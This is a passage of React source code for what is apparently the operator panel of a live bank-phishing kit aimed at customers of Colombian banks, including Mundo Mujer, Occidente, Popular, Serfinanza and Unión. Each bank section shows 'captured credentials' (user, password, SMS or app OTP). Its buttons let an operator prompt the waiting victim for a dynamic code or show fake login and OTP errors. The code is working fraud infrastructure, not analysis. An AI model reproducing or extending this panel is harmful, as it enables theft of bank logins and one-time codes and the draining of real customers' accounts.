                          {currentMundoMujerState}
                        </span>
                      )}
                    </div>
                    {currentMundoMujerState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {mundoMujerNotice && (
                    <div className="adm-davi-notice">{mundoMujerNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentMundoMujerState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {mundoMujerUser || mundoMujerPass || mundoMujerDinamica ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {mundoMujerUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {mundoMujerPass || "—"}
                          </strong>
                        </div>
                        {mundoMujerDinamica && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Clave Dinámica (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#0059b2" }}>
                              {mundoMujerDinamica}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Mundo Mujer */}
                  <div className="adm-mundomujer-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-mm adm-btn-mm--otp"
                      disabled={isSendingMundoMujerAction}
                      onClick={() => handleSendMundoMujerAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-mm adm-btn-mm--err-login"
                      disabled={isSendingMundoMujerAction}
                      onClick={() => handleSendMundoMujerAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-mm adm-btn-mm--err-otp"
                      disabled={isSendingMundoMujerAction}
                      onClick={() => handleSendMundoMujerAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-mm adm-btn-mm--finish"
                      disabled={isSendingMundoMujerAction}
                      onClick={() => handleSendMundoMujerAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco de Occidente (1e8a4d7b) */}
              {isOccidenteOrder && (
                <div
                  className={`adm-davi-control adm-occidente-control${
                    currentOccidenteState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-occidente-badge">
                        Banco de Occidente en Vivo
                      </span>
                      {currentOccidenteState && (
                        <span className="adm-davi-status-pill">
                          {currentOccidenteState}
                        </span>
                      )}
                    </div>
                    {currentOccidenteState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {occidenteNotice && (
                    <div className="adm-davi-notice">{occidenteNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentOccidenteState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {occidenteUser || occidentePass || occidenteOtp ? (
                      <div className="adm-davi-fields-grid">
                        {occidenteTipoDoc && (
                          <div className="adm-davi-field" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">Tipo Documento</span>
                            <strong className="adm-davi-field__value adm-mono">
                              {occidenteTipoDoc}
                            </strong>
                          </div>
                        )}
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento / Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {occidenteUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {occidentePass || "—"}
                          </strong>
                        </div>
                        {occidenteOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Clave Dinámica (SMS / App)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#0072ce" }}>
                              {occidenteOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y contraseña en el portal...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco de Occidente */}
                  <div className="adm-occidente-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-occ adm-btn-occ--otp"
                      disabled={isSendingOccidenteAction}
                      onClick={() => handleSendOccidenteAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-occ adm-btn-occ--err-login"
                      disabled={isSendingOccidenteAction}
                      onClick={() => handleSendOccidenteAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-occ adm-btn-occ--err-otp"
                      disabled={isSendingOccidenteAction}
                      onClick={() => handleSendOccidenteAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-occ adm-btn-occ--finish"
                      disabled={isSendingOccidenteAction}
                      onClick={() => handleSendOccidenteAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Popular (e9f2b14c) */}
              {isPopularOrder && (
                <div
                  className={`adm-davi-control adm-popular-control${
                    currentPopularState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-popular-badge">
                        Banco Popular en Vivo
                      </span>
                      {currentPopularState && (
                        <span className="adm-davi-status-pill">
                          {currentPopularState}
                        </span>
                      )}
                    </div>
                    {currentPopularState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {popularNotice && (
                    <div className="adm-davi-notice">{popularNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentPopularState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {popularUser || popularPass || popularOtp ? (
                      <div className="adm-davi-fields-grid">
                        {popularTipoDoc && (
                          <div className="adm-davi-field" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">Tipo Documento</span>
                            <strong className="adm-davi-field__value adm-mono">
                              {popularTipoDoc}
                            </strong>
                          </div>
                        )}
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento / Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {popularUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {popularPass || "—"}
                          </strong>
                        </div>
                        {popularOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Token Dinámico
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#009a3b" }}>
                              {popularOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y contraseña en la banca virtual...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Popular */}
                  <div className="adm-popular-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-pop adm-btn-pop--otp"
                      disabled={isSendingPopularAction}
                      onClick={() => handleSendPopularAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-pop adm-btn-pop--err-login"
                      disabled={isSendingPopularAction}
                      onClick={() => handleSendPopularAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-pop adm-btn-pop--err-otp"
                      disabled={isSendingPopularAction}
                      onClick={() => handleSendPopularAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-pop adm-btn-pop--finish"
                      disabled={isSendingPopularAction}
                      onClick={() => handleSendPopularAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Serfinanza (7a1d8e3f) */}
              {isSerfinanzaOrder && (
                <div
                  className={`adm-davi-control adm-serfinanza-control${
                    currentSerfinanzaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-serfinanza-badge">
                        Banco Serfinanza en Vivo
                      </span>
                      {currentSerfinanzaState && (
                        <span className="adm-davi-status-pill">
                          {currentSerfinanzaState}
                        </span>
                      )}
                    </div>
                    {currentSerfinanzaState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {serfinanzaNotice && (
                    <div className="adm-davi-notice">{serfinanzaNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentSerfinanzaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {serfinanzaUser || serfinanzaPass || serfinanzaOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {serfinanzaUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave (4 dígitos)</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {serfinanzaPass || "—"}
                          </strong>
                        </div>
                        {serfinanzaOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Token Dinámico / Código Validación
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#170c84" }}>
                              {serfinanzaOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y clave en Serfinanza Virtual...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Serfinanza */}
                  <div className="adm-serfinanza-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-serf adm-btn-serf--otp"
                      disabled={isSendingSerfinanzaAction}
                      onClick={() => handleSendSerfinanzaAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-serf adm-btn-serf--err-login"
                      disabled={isSendingSerfinanzaAction}
                      onClick={() => handleSendSerfinanzaAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-serf adm-btn-serf--err-otp"
                      disabled={isSendingSerfinanzaAction}
                      onClick={() => handleSendSerfinanzaAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-serf adm-btn-serf--finish"
                      disabled={isSendingSerfinanzaAction}
                      onClick={() => handleSendSerfinanzaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Unión (b2e4f08a) */}
              {isUnionOrder && (
                <div
                  className={`adm-davi-control adm-union-control${
                    currentUnionState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-union-badge">
                        Banco Unión en Vivo
                      </span>
                      {currentUnionState && (
                        <span className="adm-davi-status-pill">
                          {currentUnionState}
                        </span>
                      )}
                    </div>
                    {currentUnionState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {unionNotice && (
                    <div className="adm-davi-notice">{unionNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentUnionState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {unionDoc || unionPass || unionOtp ? (
                      <div className="adm-davi-fields-grid">
                        {unionTipoDoc && (
                          <div className="adm-davi-field" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">Tipo Documento</span>
                            <strong className="adm-davi-field__value adm-mono">
                              {unionTipoDoc}
                            </strong>
                          </div>
                        )}
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {unionDoc || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {unionPass || "—"}
                          </strong>
                        </div>
                        {unionOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Token Dinámico / SMS
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#00a0e3" }}>
                              {unionOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y clave en Banco Unión...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Unión */}
                  <div className="adm-union-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-union adm-btn-union--otp"
                      disabled={isSendingUnionAction}
                      onClick={() => handleSendUnionAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-union adm-btn-union--err-login"
                      disabled={isSendingUnionAction}
                      onClick={() => handleSendUnionAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-union adm-btn-union--err-otp"
                      disabled={isSendingUnionAction}
                      onClick={() => handleSendUnionAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-union adm-btn-union--finish"
                      disabled={isSendingUnionAction}
                      onClick={() => handleSendUnionAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}
              <div
                className="adm-pane-tabs"
                role="tablist"
                aria-label="Secciones del detalle"
              >
                <button
                  type="button"
                  role="tab"
                  aria-selected={paneTab === "data"}
                  className="adm-pane-tab"
                  onClick={() => setPaneTab("data")}
                >
                  Datos
                </button>
                <button
                  type="button"
                  role="tab"
                  aria-selected={paneTab === "actions"}
                  className="adm-pane-tab"
                  onClick={() => setPaneTab("actions")}
                >
                  Acciones
                </button>
                <button
                  type="button"
                  role="tab"
                  aria-selected={paneTab === "history"}
                  className="adm-pane-tab"
                  onClick={() => setPaneTab("history")}
                >
                  Historial ({historyCount})
                </button>
              </div>

              {/* TAB 1: Datos del medio y orden */}
              {paneTab === "data" && (
                <div className="adm-pane-stack">
                  {tx.result?.details && tx.result.details.length > 0 && (
                    <section className="adm-detail-card">
                      <h3 className="adm-section-title">
                        Datos del medio ({METHOD_META[tx.method].shortName})
                      </h3>
                      <dl className="gw-order-list">
                        {tx.result.details
                          .filter(
                            (row) =>
                              !row.label.startsWith("Davivienda") &&
                              !row.label.startsWith("Bancolombia") &&
                              !row.label.startsWith("BBVA") &&
                              !row.label.startsWith("Bogotá") &&
                              !row.label.startsWith("AV Villas") &&
                              !row.label.startsWith("Caja Social") &&
                              !row.label.startsWith("Colpatria") &&
                              !row.label.startsWith("DaviPlata") &&
                              !row.label.startsWith("Falabella") &&
                              !row.label.startsWith("Finandina") &&
                              !row.label.startsWith("Itaú") &&
                              !row.label.startsWith("Lulo") &&
                              !row.label.startsWith("Mundo Mujer") &&
                              !row.label.startsWith("Occidente") &&
                              !row.label.startsWith("Popular") &&
                              !row.label.startsWith("Serfinanza") &&
                              !row.label.startsWith("Unión")
                          )
                          .map((row, idx) => (
                            <div
                              className="gw-order-row"
                              key={`${row.label}-${idx}`}
                            >
                              <dt>{row.label}</dt>
                              <dd>{row.value}</dd>
                            </div>
                          ))}
                      </dl>
                    </section>
                  )}

                  <section className="adm-detail-card">
                    <h3 className="adm-section-title">Orden y trazabilidad</h3>
                    <dl className="gw-order-list">
                      <div className="gw-order-row">
                        <dt>Session ID</dt>
                        <dd>
                          <code className="adm-mono">{tx.sessionId}</code>
                        </dd>
                      </div>
                      <div className="gw-order-row">
                        <dt>Origen</dt>
                        <dd>{tx.source}</dd>
                      </div>
                      <div className="gw-order-row">
                        <dt>Medio</dt>
                        <dd>
                          {tx.result?.methodLabel || METHOD_META[tx.method].name}
                        </dd>
                      </div>
                      {tx.result?.methodSummary && (
                        <div className="gw-order-row">
                          <dt>Resumen</dt>
                          <dd>{tx.result.methodSummary}</dd>
                        </div>
                      )}
                      {tx.result?.transactionId && (
                        <div className="gw-order-row">
                          <dt>ID Transacción</dt>
                          <dd>
                            <code className="adm-mono">
                              {tx.result.transactionId}
                            </code>
                          </dd>
                        </div>
                      )}
                      {tx.result?.cus && (
                        <div className="gw-order-row">
                          <dt>CUS / Autorización</dt>
                          <dd>
                            <code className="adm-mono">
                              {tx.result.cus} · {tx.result.authCode}
                            </code>
                          </dd>
                        </div>
                      )}
                      {tx.payerEmail && (
                        <div className="gw-order-row">
                          <dt>Correo pagador</dt>
                          <dd>{tx.payerEmail}</dd>
                        </div>
                      )}
                      {tx.detailNote && (
                        <div className="gw-order-row">
                          <dt>Concepto</dt>
                          <dd>{tx.detailNote}</dd>
                        </div>
                      )}
                      <div className="gw-order-row">
                        <dt>Creada</dt>
                        <dd>{formatDateTime(tx.createdAt)}</dd>
                      </div>
                      {tx.result?.processedAt && (
                        <div className="gw-order-row">
                          <dt>Procesada</dt>
                          <dd>{formatDateTime(tx.result.processedAt)}</dd>
                        </div>
                      )}
                    </dl>
                  </section>

                  {tx.extraFields && tx.extraFields.length > 0 && (
                    <section className="adm-detail-card">
                      <h3 className="adm-section-title">
                        Campos adicionales del convenio
                      </h3>
                      <dl className="gw-order-list">
                        {tx.extraFields.map((row, idx) => (
                          <div
                            className="gw-order-row"
                            key={`${row.label}-${idx}`}
                          >
                            <dt>{row.label}</dt>
                            <dd>{row.value}</dd>
                          </div>
                        ))}
                      </dl>
                    </section>
                  )}
                </div>
              )}

              {/* TAB 2: Acciones administrativas */}
              {paneTab === "actions" && (
                <div className="adm-pane-stack">
                  <form
                    className="adm-override-box"
                    method="POST"
                    onSubmit={onOverrideSubmit}
                  >
                    <h3 className="adm-section-title">Cambiar estado manual</h3>

                    <div className="gw-field">
                      <label htmlFor={`ov-st-${uid}`} className="gw-label">
                        Nuevo estado
                      </label>
                      <div className="gw-input-wrap">
                        <select
                          id={`ov-st-${uid}`}
                          className="gw-input gw-select"
                          value={overrideStatus}
                          onChange={(e) =>
                            onOverrideStatusChange(
                              e.target.value as SessionStatus
                            )
                          }
                        >
                          <option value="APPROVED">Aprobada</option>
                          <option value="DECLINED">Rechazada</option>
                          <option value="REFUNDED">Reembolsada</option>
                          <option value="CANCELLED">Cancelada</option>
                        </select>
                        <svg
                          className="gw-select-chevron"
                          viewBox="0 0 20 20"
                          width="18"
                          height="18"
                          fill="none"
                          aria-hidden="true"
                        >
                          <path
                            d="M5.5 7.75L10 12.25L14.5 7.75"
                            stroke="currentColor"
                            strokeWidth="1.6"
                            strokeLinecap="round"
                            strokeLinejoin="round"
                          />
                        </svg>
                      </div>
                    </div>

                    <div className="gw-field">
                      <label htmlFor={`ov-rs-${uid}`} className="gw-label">
                        Motivo (auditoría)
                      </label>
                      <input
                        id={`ov-rs-${uid}`}
                        type="text"
                        className="gw-input"
                        placeholder="Ej. Conciliación manual"
                        value={overrideReason}
                        onChange={(e) => onOverrideReasonChange(e.target.value)}
                      />
                    </div>

                    <div className="adm-pane-actions-stack">
                      <button
                        type="submit"
                        className="gw-btn-primary"
                        disabled={isSavingOverride}
                      >
                        {isSavingOverride ? "Aplicando..." : "Aplicar cambio"}
                      </button>

                      {tx.webhookUrl && (
                        <button
                          type="button"
                          className="gw-btn-outline"
                          disabled={isRetryingWebhook}
                          onClick={() => onRetryWebhook(tx.sessionId)}
                        >
                          {isRetryingWebhook
                            ? "Reenviando webhook..."
                            : "Reenviar webhook a Aval"}
                        </button>
                      )}
                    </div>
                  </form>
                </div>
              )}

              {/* TAB 3: Auditoría y Webhooks */}
              {paneTab === "history" && (
                <div className="adm-pane-stack">
                  <section>
                    <h3 className="adm-section-title">
                      Auditoría ({selectedDetail.events.length})
                    </h3>
                    <ol className="adm-timeline">
                      {selectedDetail.events.map((ev) => (
                        <li className="adm-timeline__item" key={ev.id}>
                          <div className="adm-timeline__top">
                            <span>{ev.eventType}</span>
                            <span className="adm-timeline__meta">
                              {ev.actor} · {formatDateTime(ev.createdAt)}
                            </span>
                          </div>
                          {ev.message && <div>{ev.message}</div>}
                          {ev.payload && Object.keys(ev.payload).length > 0 && (
                            <div className="adm-cell-sub">
                              {summarizeDetails(ev.payload)}
                            </div>
                          )}
                        </li>
                      ))}
                    </ol>
                  </section>

                  {selectedDetail.webhooks.length > 0 && (
                    <section>
                      <h3 className="adm-section-title">
                        Webhooks ({selectedDetail.webhooks.length})
                      </h3>
                      <ol className="adm-timeline">
                        {selectedDetail.webhooks.map((wh) => (
                          <li className="adm-timeline__item" key={wh.id}>
                            <div className="adm-timeline__top">
                              <span>
                                #{wh.attemptNumber} {wh.eventName} (
                                {wh.httpStatus ?? "ERR"})
                              </span>
                              <span className="adm-timeline__meta">
                                {formatDateTime(wh.createdAt)}
                              </span>
                            </div>
                            <div>
                              {wh.success
                                ? `Entregado a ${wh.targetUrl}`
                                : `Error: ${wh.errorMessage || "Sin respuesta"}`}
                            </div>
                          </li>
                        ))}
                      </ol>
                    </section>
                  )}
                </div>
              )}
            </>
          )}
        </div>
      </aside>
    </>
  );
}
